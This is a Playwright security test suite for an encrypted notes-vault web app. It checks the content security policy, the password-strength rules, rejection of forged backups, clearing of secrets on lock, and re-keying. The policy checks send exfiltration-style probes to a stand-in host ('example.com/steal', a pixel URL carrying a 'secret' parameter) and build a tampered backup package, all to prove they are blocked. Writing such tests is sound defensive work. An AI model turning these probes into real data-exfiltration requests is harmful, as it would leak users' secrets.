// Checks for the fixes that came out of the security review.
const { chromium } = require('/opt/npm-tools/node_modules/playwright');
const assert = require('assert');
const fs = require('fs'), path = require('path'), http = require('http');

(async () => {
  const step = s => console.log('ok  ', s);
  const html = fs.readFileSync(path.join(__dirname, 'index.html'));
  const server = http.createServer((q, r) => { r.writeHead(200, { 'content-type': 'text/html' }); r.end(html); }).listen(0);
  const browser = await chromium.launch({ executablePath: '/usr/bin/google-chrome', args: ['--no-sandbox'] });
  const page = await (await browser.newContext({ viewport: { width: 420, height: 900 }, acceptDownloads: true })).newPage(); const errors = [];
  page.on('pageerror', e => errors.push(String(e)));
  const toast = t => page.waitForFunction(x => document.querySelector('#toast').textContent.includes(x), t, { timeout: 60000 }).catch(async e => { throw new Error('waiting for toast "' + t + '" but it says "' + await page.textContent('#toast') + '"; dialog: ' + (await page.locator('.modal').count() ? (await page.textContent('.modal')).slice(0, 200) : 'none')); });
  await page.goto('http://localhost:' + server.address().port + '/'); await page.waitForSelector('#new-vault');

  // ---- the page only runs its own scripts and only talks to Dropbox ----
  const csp = await page.getAttribute('meta[http-equiv="Content-Security-Policy"]', 'content');
  assert(csp.includes("default-src 'none'") && !csp.includes("'unsafe-inline' 'wasm") && !/script-src[^;]*unsafe-inline/.test(csp) && !/script-src[^;]*unsafe-eval'/.test(csp.replace(/wasm-unsafe-eval/g, '')));
  const probe = await page.evaluate(async () => {
    const out = {};
    const s = document.createElement('script'); s.textContent = 'window.__injected = 1'; document.head.append(s); out.injected = window.__injected;
    // run from the page's own timer: the test harness itself is exempt from the eval rule
    out.evalBlocked = await new Promise(r => setTimeout(() => { try { (0, eval)('1 + 1'); r(false); } catch (e) { r(true); } }, 0));
    try { await fetch('https://example.com/steal?x=1', { mode: 'no-cors' }); out.fetched = true; } catch (e) { out.fetchBlocked = true; }
    const img = new Image(); out.imgBlocked = await new Promise(r => { img.onerror = () => r(true); img.onload = () => r(false); img.src = 'https://example.com/pixel.png?secret=1'; setTimeout(() => r('timeout'), 4000); });
    return out;
  });
  assert.strictEqual(probe.injected, undefined, 'an injected script does not run'); assert(probe.evalBlocked, 'eval is blocked'); assert(probe.fetchBlocked, 'requests to other sites are blocked'); assert.strictEqual(probe.imgBlocked, true, 'images from other sites are blocked');
  step('content security policy: injected scripts, eval, and requests or images to other sites are all blocked');

  // ---- the strength meter no longer flatters predictable passwords ----
  const rate = p => page.evaluate(x => strength(x), p);
  for (const weak of ['Summer2026!!', 'Liverpool1989!', 'Jennifer123456', 'aaaaaaaaaaaaaaaa', 'abcdefghijklmnop', 'Monday Monday Monday', 'Dragon!!!!!!!!'])
    assert.strictEqual((await rate(weak)).ok, false, weak + ' should be refused');
  for (const weak of ['Summer2026!!', 'Tr0ub4dor&3xyz', 'September-2026-Holiday']) assert((await rate(weak)).bits < 65, weak + ' must not qualify for a zip');
  for (const good of ['lamp river cactus violin orbit mango', 'kT9#mQ2$vX7!pL4&wZ', 'qhzjkuwyebxnmtrpoias', 'correct horse battery staple']) assert.strictEqual((await rate(good)).ok, true, good + ' should be accepted');
  assert((await rate('lamp river cactus violin orbit mango')).bits >= 65); assert((await rate('kT9#mQ2$vX7!pL4&wZ')).bits >= 65);
  assert.strictEqual((await rate('relatable condiment unrated liver unwelcome radiation')).ok, true); assert.strictEqual((await rate('welcome2024!')).ok, false); assert.strictEqual((await rate('MyPassword123456')).ok, false);
  assert((await rate('abc')).bits > 0 && (await rate('abc')).label.startsWith('Weak')); assert.strictEqual((await rate('')).bits, 0);
  step('passphrases built from a word, a year and a symbol are rated weak; random words and random characters pass');

  // ---- a doctored backup package cannot overwrite or delete notes ----
  await page.click('#new-vault'); await page.fill('#cv-name', 'Audit'); await page.click('#cv-suggest'); const pass = await page.textContent('#cv-suggested');
  await page.click('#cv-go'); await page.waitForSelector('#rc-sk', { timeout: 90000 }); await page.check('#rc-chk'); await page.click('#rc-go'); await page.waitForSelector('#new-note');
  for (const [t, b] of [['Keep me', 'the genuine text'], ['Delete target', 'still here']]) {
    await page.click('#new-note'); await page.fill('#ed-title', t); await page.fill('#ed-body', b);
    await page.waitForFunction(() => document.querySelector('#ed-status').textContent === 'Saved and encrypted', null, { timeout: 15000 });
  }
  const pkg = JSON.parse(await page.evaluate(async () => VN.makePackage([VN.packVault(S.vault, await Store.allItems(S.vault.id))])));
  const ids = await page.evaluate(() => [...S.notes.values()].map(n => ({ id: n.id, title: n.title })));
  const keepId = ids.find(n => n.title === 'Keep me').id, delId = ids.find(n => n.title === 'Delete target').id;
  const forged = JSON.parse(JSON.stringify(pkg)), far = Date.now() + 1e10;
  for (const it of forged.vaults[0].items) {
    if (it.id === keepId) { it.mt = far; const raw = Buffer.from(it.ct, 'base64'); raw[5] ^= 1; it.ct = raw.toString('base64'); }          // a "newer" copy with altered contents
    if (it.id === delId) { it.type = 'tomb'; it.was = 'note'; it.mt = far; delete it.wk; delete it.iv; delete it.ct; }                       // a "newer" deletion
  }
  forged.vaults[0].items.push({ id: 'extra-unstamped', type: 'note', ref: '', wk: forged.vaults[0].items.find(i => i.id === keepId).wk, iv: forged.vaults[0].items.find(i => i.id === keepId).iv, ct: forged.vaults[0].items.find(i => i.id === keepId).ct });
  const unlock = async () => { await page.click('[data-open]'); await page.fill('#ul-pass', pass); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 }); };
  await page.click('#lock'); await page.waitForSelector('[data-open]');
  await page.setInputFiles('#import-file', { name: 'forged.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(forged)) });
  await page.click('.modal .btn.primary'); await toast('held ready');
  assert.strictEqual(await page.evaluate(async id => (await Store.get(id)).type, delId), 'note', 'nothing is touched while the vault is locked');
  await unlock(); await toast('failed the vault\'s integrity check');
  const after = await page.evaluate(() => [...S.notes.values()].map(n => n.title + '=' + n.body).sort());
  assert.deepStrictEqual(after, ['Delete target=still here', 'Keep me=the genuine text']);
  assert.strictEqual(await page.evaluate(async () => (await Store.allItems('pending:' + S.vault.id)).length), 0, 'the held copy is cleared'); assert.strictEqual(await page.evaluate(() => !!S.vault.pendingImport), false);
  // a genuine package still merges: an edit made after the export survives, and a note deleted after it comes from the package only if newer
  await page.click('text=Keep me'); await page.click('#ed-mode'); await page.fill('#ed-body', 'edited after the export'); await page.waitForFunction(() => document.querySelector('#ed-status').textContent === 'Saved and encrypted', null, { timeout: 15000 });
  const later = JSON.parse(await page.evaluate(async () => VN.makePackage([VN.packVault(S.vault, await Store.allItems(S.vault.id))])));
  await page.fill('#ed-body', 'rolled back by mistake'); await page.waitForFunction(() => document.querySelector('#ed-status').textContent === 'Saved and encrypted', null, { timeout: 15000 });
  await page.click('#lock'); await page.waitForSelector('[data-open]');
  await page.setInputFiles('#import-file', { name: 'old.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(pkg)) }); await page.click('.modal .btn.primary'); await toast('held ready');
  await unlock(); await toast('Imported package');
  assert.strictEqual(await page.evaluate(id => S.notes.get(id).body, keepId), 'rolled back by mistake', 'an older genuine package does not replace newer notes');
  step('a doctored package is held until unlock, then every forged entry is refused; an older genuine package changes nothing newer');

  // ---- nothing taken out of the vault stays on the Tools screen after locking ----
  await page.click('#settings'); await page.click('#set-split'); await page.fill('#ask-pass', pass); await page.click('.modal button[type=submit]'); await page.waitForSelector('#ks-secret');
  assert((await page.inputValue('#ks-secret')).includes('Secret Key: V1-'));
  await page.click('#tool-back'); await page.click('#open-keys'); await page.fill('#pk-name', 'Me'); await page.click('#pk-create'); await page.waitForSelector('#pk-card');
  await page.fill('#pk-text', 'private words'); await page.click('#pk-enc'); await page.waitForSelector('#pk-out'); const sealed = await page.inputValue('#pk-out');
  await page.click('#pk-clear'); await page.fill('#pk-text', sealed); await page.click('#pk-dec'); await page.waitForFunction(() => (document.querySelector('#pk-out') || {}).value === 'private words');
  await page.click('#tab-notes'); await page.click('#lock'); await page.waitForSelector('[data-open]'); await page.click('#tab-tools');
  assert.strictEqual(await page.locator('#pk-out').count(), 0); assert(!(await page.textContent('body')).includes('private words'));
  if (await page.locator('#tool-back').count()) await page.click('#tool-back'); await page.click('#open-split'); assert.strictEqual(await page.inputValue('#ks-secret'), '');
  assert.strictEqual(await page.evaluate(() => JSON.stringify([T.ks.secret, T.ks.pieces, T.pk.out, T.pk.text])), '["",null,null,""]');
  step('after locking, the Secret Key in the splitter and a decrypted message are gone from the Tools tab');

  // ---- a device can be told not to keep the Secret Key ----
  await page.click('#tab-notes'); await unlock();
  const sk = await page.evaluate(() => S.sk); assert(/^V1-/.test(sk)); assert.strictEqual(await page.evaluate(async () => (await Store.vaults())[0].sk), sk, 'kept by default');
  await page.click('#settings'); await page.click('#set-forgetsk'); await page.click('.modal .btn.danger'); await page.fill('#ask-pass', pass); await page.click('.modal button[type=submit]'); await toast('ask for the Secret Key at every unlock');
  await page.keyboard.press('Escape');
  const stored = await page.evaluate(async () => JSON.stringify((await Store.vaults())[0], (k, v) => v instanceof Uint8Array ? '[bytes]' : v)); assert(!stored.includes(sk) && !stored.includes(sk.replace(/-/g, '')), 'the key is no longer anywhere in the stored vault record');
  await page.click('#lock'); await page.waitForSelector('[data-open]'); assert((await page.textContent('body')).includes('Asks for its Secret Key every time'));
  await page.click('[data-open]'); await page.waitForSelector('#ul-sk'); await page.fill('#ul-pass', pass); await page.fill('#ul-sk', 'V1-AAAAA-AAAAA-AAAAA-AAAAA-AAAAA-0'); await page.click('#ul-go'); await toast('do not open this vault');
  await page.fill('#ul-sk', sk); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 });
  assert.strictEqual(await page.evaluate(async () => (await Store.vaults())[0].sk), null, 'still not kept after a successful unlock'); assert.strictEqual(await page.evaluate(() => S.notes.size), 2);
  await page.click('#settings'); await page.click('#set-forgetsk'); await toast('kept on this device again'); assert.strictEqual(await page.evaluate(async () => (await Store.vaults())[0].sk), sk);
  await page.keyboard.press('Escape');
  step('with "do not keep the Secret Key" on, storage holds no key, every unlock needs it, and a wrong key is refused');

  // ---- re-keying: everything moves to a fresh vault with a new underlying key ----
  const attach = Buffer.from('ATTACHMENT-BYTES-'.repeat(500));
  await page.click('text=Keep me'); await page.click('#ed-mode'); await page.click('summary:has-text("Files and photos")'); await page.setInputFiles('#att-file', { name: 'deed.bin', mimeType: 'application/octet-stream', buffer: attach });
  await page.waitForFunction(() => [...S.notes.values()].some(n => n.atts.length === 1)); await page.waitForFunction(() => document.querySelector('#ed-status').textContent === 'Saved and encrypted', null, { timeout: 15000 });
  const before = await page.evaluate(async () => ({ id: S.vault.id, count: (await Store.allItems(S.vault.id)).filter(r => r.type !== 'tomb').length, key: S.keys.me.keys, notes: [...S.notes.values()].map(n => n.title + '=' + n.body).sort() }));
  await page.click('#settings'); await page.click('#set-rekey'); await page.click('#warn-ok'); await page.fill('#ask-pass', pass); await page.click('.modal button[type=submit]');
  await page.waitForSelector('#rk-1'); await page.fill('#rk-1', pass); await page.fill('#rk-2', pass); await page.click('#rk-go'); await toast('current passphrase');
  await page.click('#rk-suggest'); const pass2 = await page.inputValue('#rk-1'); assert.strictEqual(pass2.split(' ').length, 6); await page.click('#rk-go');
  await page.waitForSelector('#rc-sk', { timeout: 120000 }); const sk2 = await page.textContent('#rc-sk'); assert(/^V1-/.test(sk2) && sk2 !== sk, 'a new Secret Key');
  await page.check('#rc-chk'); await page.click('#rc-go'); await page.waitForSelector('#new-note');
  const now = await page.evaluate(async () => {
    const note = [...S.notes.values()].find(n => n.title === 'Keep me'), rec = await Store.get(note.atts[0].id);
    return { id: S.vault.id, name: S.vault.name, count: (await Store.allItems(S.vault.id)).length, key: S.keys && S.keys.me.keys, keysId: S.keys && S.keys.id, notes: [...S.notes.values()].map(n => n.title + '=' + n.body).sort(),
      file: new TextDecoder().decode(await VN.openItem(S.session, rec)), names: S.vaults.map(v => v.name).sort(), noteIds: [...S.notes.keys()] };
  });
  assert.notStrictEqual(now.id, before.id); assert.strictEqual(now.name, 'Audit'); assert.deepStrictEqual(now.names, ['Audit', 'Audit (old)']); assert.strictEqual(now.count, before.count, 'every item was copied, saved versions included');
  assert.deepStrictEqual(now.notes, before.notes); assert.strictEqual(now.file, attach.toString()); assert.strictEqual(now.key, before.key, 'the personal key came across'); assert.strictEqual(now.keysId, 'keys-' + now.id);
  // the old credentials open the old vault only; the new vault's stored data shares nothing with the old one
  const shared = await page.evaluate(async ([a, b]) => { const hex = r => r.ct ? Array.from(r.ct.subarray(0, 24)).join(',') : ''; const A = new Set((await Store.allItems(a)).map(hex)); return (await Store.allItems(b)).filter(r => A.has(hex(r))).length; }, [before.id, now.id]); assert.strictEqual(shared, 0);
  const cross = await page.evaluate(async ([oldPass, oldSk]) => { try { await VN.openVault(S.vault, oldPass, oldSk); return 'opened'; } catch (e) { return e.message; } }, [pass, sk]); assert(/do not open/.test(cross), 'old passphrase and Secret Key do not open the new vault');
  const cross2 = await page.evaluate(async ([oldPass, newSk]) => { try { await VN.openVault(S.vault, oldPass, newSk); return 'opened'; } catch (e) { return e.message; } }, [pass, sk2]); assert(/do not open/.test(cross2));
  await page.click('#lock'); await page.waitForSelector('[data-open]');
  await page.click('[data-open="' + now.id + '"]'); await page.fill('#ul-pass', pass2); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 }); assert.strictEqual(await page.evaluate(() => S.notes.size), 2);
  await page.click('#lock'); await page.waitForSelector('[data-open]');
  await page.click('[data-open="' + before.id + '"]'); await page.fill('#ul-pass', pass); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 });
  assert.deepStrictEqual(await page.evaluate(() => [...S.notes.values()].map(n => n.title + '=' + n.body).sort()), before.notes, 'the old vault is untouched apart from its name');
  step('re-keying copies every note, file, version and the personal key into a new vault with a new key, Secret Key and passphrase; the old one is kept');

  // ---- weak passwords and chosen Secret Keys: allowed, after one clear warning ----
  await page.click('#lock'); await page.waitForSelector('[data-open]'); await page.click('#new-vault'); await page.fill('#cv-name', 'Mine');
  const meter = async id => page.textContent('#' + id);
  await page.click('#cv-go'); await toast('Enter a password'); await page.fill('#cv-pass', '1234'); await page.fill('#cv-pass2', '1234');
  assert((await meter('m-device')).startsWith('Weak')); assert(/^Strong, about 1\d\d bits/.test(await meter('m-copy')), 'the generated key carries a stolen copy');
  await page.check('#sk-own'); await page.click('#cv-go'); await toast('Type your Secret Key');
  await page.fill('#sk-text', '1234'); assert((await meter('m-copy')).startsWith('Weak')); await page.click('#cv-go');
  let warn = await meter('weak-note'); assert(warn.includes('password is weak') && warn.includes('same as the password') && warn.includes('stolen Dropbox copy'), warn);
  const chosen = 'lamp river Cactus violin orbit mango'; await page.fill('#sk-text', chosen); assert.strictEqual(await page.textContent('#cv-go'), 'Create vault', 'a change withdraws the go-ahead');
  assert(/^(Good|Strong)/.test(await meter('m-copy'))); assert.strictEqual(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true);
  if (process.env.SHOT) await page.screenshot({ path: process.env.SHOT, fullPage: true });
  await page.click('#cv-go'); warn = await meter('weak-note'); assert(warn.includes('password is weak') && !warn.includes('Secret Key is')); assert.strictEqual(await page.locator('#rc-sk').count(), 0);
  await page.click('#cv-go'); await page.waitForSelector('#rc-sk', { timeout: 90000 }); assert.strictEqual(await page.textContent('#rc-sk'), chosen, 'shown exactly as typed');
  assert((await page.evaluate(() => recoverySheet(S.vault))).includes('Secret Key:  ' + chosen + '\n'), 'the sheet prints the chosen key as typed');
  assert(!(await page.evaluate(async () => VN.makePackage([VN.packVault(S.vault, await Store.allItems(S.vault.id))]))).includes(chosen), 'and a backup does not contain it');
  await page.check('#rc-chk'); await page.click('#rc-go'); await page.waitForSelector('#new-note');
  const mine = await page.evaluate(() => S.vault.id);
  // typed on a device that does not have the key
  await page.evaluate(async id => { const v = (await Store.vaults()).find(x => x.id === id); v.sk = null; await Store.putVault(v); }, mine);
  await page.click('#lock'); await page.waitForSelector('[data-open]'); await page.click('[data-open="' + mine + '"]'); await page.waitForSelector('#ul-sk');
  await page.fill('#ul-pass', '1234'); await page.fill('#ul-sk', chosen.toLowerCase()); await page.click('#ul-go'); await toast('do not open this vault');
  await page.fill('#ul-sk', chosen); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 }); assert.strictEqual(await page.evaluate(() => S.sk), chosen); 
  // nothing in this device's storage holds the words, in any table, readable or as raw bytes; only the scrambled code is there
  const words = chosen.split(' ').slice(0, 3).join(' ');
  const dumpAll = () => page.evaluate(async () => { const seen = [], walk = x => { if (x == null) return; if (typeof x === 'string') seen.push(x); else if (x instanceof Uint8Array || x instanceof ArrayBuffer) seen.push(new TextDecoder('latin1').decode(x)); else if (typeof x === 'object') for (const [k, v] of Object.entries(x)) { seen.push(k); walk(v); } };
    for (const { name } of await indexedDB.databases()) { const db = await new Promise((r, j) => { const q = indexedDB.open(name); q.onsuccess = () => r(q.result); q.onerror = j; }); for (const t of db.objectStoreNames) walk(await new Promise((r, j) => { const q = db.transaction(t).objectStore(t).getAll(); q.onsuccess = () => r(q.result); q.onerror = j; })); db.close(); }
    walk({ ...localStorage }); walk({ ...sessionStorage }); return seen.join('\n'); });
  const storedRec = () => page.evaluate(async id => { const v = (await Store.vaults()).find(x => x.id === id); return { sk: v.sk, sealed: !!v.skWords, chosen: v.skChosen }; }, mine);
  let st = await storedRec(); assert(/^V1-/.test(st.sk) && st.sealed && st.chosen, JSON.stringify(st)); let all = await dumpAll(); assert(all.includes(st.sk) && !all.includes(words), 'the words are not readable in storage');
  // the everyday unlock, with only the scrambled code on the device, still shows the words
  await page.click('#lock'); await page.waitForSelector('[data-open]'); assert.strictEqual(await page.evaluate(() => S.sk), null); await page.click('[data-open="' + mine + '"]'); assert.strictEqual(await page.locator('#ul-sk').count(), 0);
  await page.fill('#ul-pass', '1234'); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 }); assert.strictEqual(await page.evaluate(() => S.sk), chosen);
  // a device left by 0.25.2 with the words stored readable is put right at the next unlock
  await page.evaluate(async ([id, w]) => { const v = (await Store.vaults()).find(x => x.id === id); v.sk = w; delete v.skWords; await Store.putVault(v); }, [mine, chosen]); assert((await dumpAll()).includes(words), 'the check itself can see readable words');
  await page.click('#lock'); await page.waitForSelector('[data-open]'); await page.click('[data-open="' + mine + '"]'); await page.fill('#ul-pass', '1234'); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 });
  assert.strictEqual(await page.evaluate(() => S.sk), chosen); assert.deepStrictEqual(await storedRec(), st); assert(!(await dumpAll()).includes(words));
  // turning "do not keep" on and off again never writes the words either
  await page.click('#settings'); await page.click('#set-forgetsk'); await page.click('.modal .btn.danger'); await page.fill('#ask-pass', '1234'); await page.click('.modal button[type=submit]'); await toast('ask for the Secret Key at every unlock'); assert.strictEqual((await storedRec()).sk, null);
  await page.click('#set-forgetsk'); await toast('kept on this device again'); assert.deepStrictEqual(await storedRec(), st); await page.keyboard.press('Escape');
  // switching back to a generated key, and changing the password to another weak one, from Settings
  await page.click('#settings'); await page.click('#set-newsk'); await page.click('#warn-ok'); await page.fill('#ask-pass', '1234'); await page.click('.modal button[type=submit]'); await page.waitForSelector('#newsk-go');
  await page.click('#newsk-go'); await page.waitForSelector('#newsk-val', { timeout: 30000 }); const gen2 = await page.textContent('#newsk-val'); assert(/^V1-/.test(gen2)); assert.strictEqual(await page.evaluate(() => S.vault.skChosen), false); assert.strictEqual((await storedRec()).sealed, false, 'the old words go with the old key'); await page.check('#newsk-ok'); await page.click('#newsk-done');
  await page.click('#settings'); await page.click('#set-pass'); await page.click('#warn-ok'); await page.fill('#ask-pass', '1234'); await page.click('.modal button[type=submit]'); await page.waitForSelector('#np-1');
  await page.fill('#np-1', 'abc'); await page.fill('#np-2', 'abc'); await page.check('#np-ok'); await page.click('.modal button[type=submit]'); await page.waitForSelector('#weak-note:not([hidden])'); await page.click('.modal button[type=submit]'); await toast('Passphrase changed');
  await page.click('#lock'); await page.waitForSelector('[data-open]'); await page.click('[data-open="' + mine + '"]'); await page.fill('#ul-pass', 'abc'); await page.click('#ul-go'); await page.waitForSelector('#new-note', { timeout: 90000 });
  const PASS3 = 'cactus mango orbit violin lamp river';
  // re-keying to a chosen key: shown as typed, never written readable
  await page.click('#settings'); await page.click('#set-rekey'); await page.click('#warn-ok'); await page.fill('#ask-pass', 'abc'); await page.click('.modal button[type=submit]'); await page.waitForSelector('#rk-1');
  const own2 = 'Quiet harbour  lantern sixty pine'; await page.fill('#rk-1', PASS3); await page.fill('#rk-2', PASS3); await page.check('#sk-own'); await page.fill('#sk-text', own2); await page.click('#rk-go');
  if (!(await page.waitForSelector('#rc-sk', { timeout: 4000 }).catch(() => null))) { await page.click('#rk-go'); await page.waitForSelector('#rc-sk', { timeout: 90000 }); }
  assert.strictEqual(await page.textContent('#rc-sk'), own2); assert(!(await dumpAll()).includes('harbour')); await page.check('#rc-chk'); await page.click('#rc-go'); await page.waitForSelector('#new-note'); assert.strictEqual(await page.evaluate(() => S.sk), own2); assert(!(await dumpAll()).includes('harbour'));
  step('weak passwords are allowed after one warning; a chosen Secret Key is shown, printed and typed exactly as chosen, and can be swapped for a generated one');

  assert.deepStrictEqual(errors, [], 'page errors: ' + errors.join(' | '));
  await browser.close(); server.close();
  console.log('ALL SECURITY CHECKS PASSED');
})().catch(e => { console.error('SECURITY TEST FAIL:', String(e && e.stack || e).slice(0, 900)); process.exit(1); });
